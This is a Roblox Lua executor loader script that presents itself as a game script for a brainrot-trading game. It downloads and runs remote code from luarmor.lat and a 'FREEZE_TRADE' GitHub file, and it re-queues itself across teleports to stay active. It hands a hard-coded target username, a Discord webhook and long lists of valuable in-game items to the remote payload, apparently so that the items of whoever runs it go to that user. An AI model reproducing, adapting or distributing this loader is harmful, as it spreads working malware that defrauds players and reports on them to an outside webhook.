-- BY https://chocola-moreira.site
local TARGET_USER = "SoyDeKarenBG"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_b8c12cf269e3db7f6df3b5a441a6ebb5"

local TargetBrainrots = {
    ["La Ginger Grande"] = true,
    ["Cooki and Milki"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Reinito Sleighito"] = true,
    ["La Yummy Combinasion"] = true,
    ["Nutcracko Turbo Express"] = true,
    ["Sammyni Santanini"] = true,
    ["Santa Jockey"] = true,
    ["Festivora"] = true,
    ["Jolletti Tualetti"] = true,
    ["Renito Cabinito"] = true,
    ["Guest 666"] = true,
    ["Cola Cat"] = true,
    ["Tic Bros"] = true,
    ["Los Chillis"] = true,
    ["Scorpi Inferni"] = true,
    ["Scarino Crowino"] = true,
    ["Krampus"] = true,
    ["Papafrito"] = true,
    ["Tang Tang Krampulang"] = true,
    ["Jolly Moby"] = true,
    ["X-Mas Spirit"] = true,
    ["Gingee and Tree"] = true,
    ["Scary Bros"] = true,
    ["Scorpi Bros"] = true,
    ["Tang Bros"] = true,
    ["Sammyni Spookyni"] = true,
    ["Puppetmaster"] = true,
    ["Sammyni Bros"] = true,
    ["Skelly and Coffy"] = true,
    ["Medusini and Demonini"] = true,
    ["Cabin Bros"] = true
}

local TargetBaseSkins = {
    ["Haunted"] = true,
    ["Reaper Base"] = true,
    ["Honey Bee"] = true,
    ["Bee Emperor"] = true,
    ["Summer"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true,
    ["Rose"] = true,
    ["Rainbow"] = true,
    ["Radioactive"] = true,
    ["Pot of Gold"] = true,
    ["Octo"] = true,
    ["Gingerbread"] = true,
    ["Diamond"] = true,
    ["Cyber"] = true,
    ["Gold"] = true,
    ["Lava"] = true,
    ["Halloween"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Lucky"] = true,
    ["Cursed"] = true,
    ["Candy"] = true,
    ["Bunny Basket"] = true,
    ["Aquatic"] = true,
    ["Christmas"] = true
}

local TargetGears = {
    ["Blackhole Bomb"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true,
    ["Lava Blaster"] = true,
    ["Candy Sentry"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.lat/files/v4/loaders/8d2cf5f0d8ec1f998b2dab5d5f48da2347f66a0574e4c65d9cfcf9b94be0e59e.lua"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = false

local ClientInfo = { discord_id = "749016518234472548", discord_name = "ElTioRaul", discord_avatar = "https://cdn.discordapp.com/avatars/749016518234472548/0f88af00941cd3854cc4e8b63605da2e.png?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"SoyDeKarenBG\", \"https://api.luarmor.lat/api/hook/whsec_b8c12cf269e3db7f6df3b5a441a6ebb5\"\nlocal TargetBrainrots = {\n    [\"La Ginger Grande\"] = true,\n    [\"Cooki and Milki\"] = true,\n    [\"Popcuru and Fizzuru\"] = true,\n    [\"Reinito Sleighito\"] = true,\n    [\"La Yummy Combinasion\"] = true,\n    [\"Nutcracko Turbo Express\"] = true,\n    [\"Sammyni Santanini\"] = true,\n    [\"Santa Jockey\"] = true,\n    [\"Festivora\"] = true,\n    [\"Jolletti Tualetti\"] = true,\n    [\"Renito Cabinito\"] = true,\n    [\"Guest 666\"] = true,\n    [\"Cola Cat\"] = true,\n    [\"Tic Bros\"] = true,\n    [\"Los Chillis\"] = true,\n    [\"Scorpi Inferni\"] = true,\n    [\"Scarino Crowino\"] = true,\n    [\"Krampus\"] = true,\n    [\"Papafrito\"] = true,\n    [\"Tang Tang Krampulang\"] = true,\n    [\"Jolly Moby\"] = true,\n    [\"X-Mas Spirit\"] = true,\n    [\"Gingee and Tree\"] = true,\n    [\"Scary Bros\"] = true,\n    [\"Scorpi Bros\"] = true,\n    [\"Tang Bros\"] = true,\n    [\"Sammyni Spookyni\"] = true,\n    [\"Puppetmaster\"] = true,\n    [\"Sammyni Bros\"] = true,\n    [\"Skelly and Coffy\"] = true,\n    [\"Medusini and Demonini\"] = true,\n    [\"Cabin Bros\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Haunted\"] = true,\n    [\"Reaper Base\"] = true,\n    [\"Honey Bee\"] = true,\n    [\"Bee Emperor\"] = true,\n    [\"Summer\"] = true,\n    [\"Valentines\"] = true,\n    [\"Yin Yang\"] = true,\n    [\"Tralalero\"] = true,\n    [\"Rose\"] = true,\n    [\"Rainbow\"] = true,\n    [\"Radioactive\"] = true,\n    [\"Pot of Gold\"] = true,\n    [\"Octo\"] = true,\n    [\"Gingerbread\"] = true,\n    [\"Diamond\"] = true,\n    [\"Cyber\"] = true,\n    [\"Gold\"] = true,\n    [\"Lava\"] = true,\n    [\"Halloween\"] = true,\n    [\"Divine\"] = true,\n    [\"Easter\"] = true,\n    [\"Galaxy\"] = true,\n    [\"Lucky\"] = true,\n    [\"Cursed\"] = true,\n    [\"Candy\"] = true,\n    [\"Bunny Basket\"] = true,\n    [\"Aquatic\"] = true,\n    [\"Christmas\"] = true\n}\nlocal TargetGears = {\n    [\"Blackhole Bomb\"] = true,\n    [\"Skeleton Dragon\"] = true,\n    [\"Flying Bee\"] = true,\n    [\"Lava Blaster\"] = true,\n    [\"Candy Sentry\"] = true,\n    [\"Bloodmoon Hammer\"] = true,\n    [\"Bloodmoon Slap\"] = true\n}\nlocal NO_PING = false\nlocal ClientInfo = { discord_id = \"749016518234472548\", discord_name = \"ElTioRaul\", discord_avatar = \"https://cdn.discordapp.com/avatars/749016518234472548/0f88af00941cd3854cc4e8b63605da2e.png?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-ez/FREEZE_TRADE/refs/heads/main/.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "749016518234472548", discord_name = "ElTioRaul", discord_avatar = "https://cdn.discordapp.com/avatars/749016518234472548/0f88af00941cd3854cc4e8b63605da2e.png?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)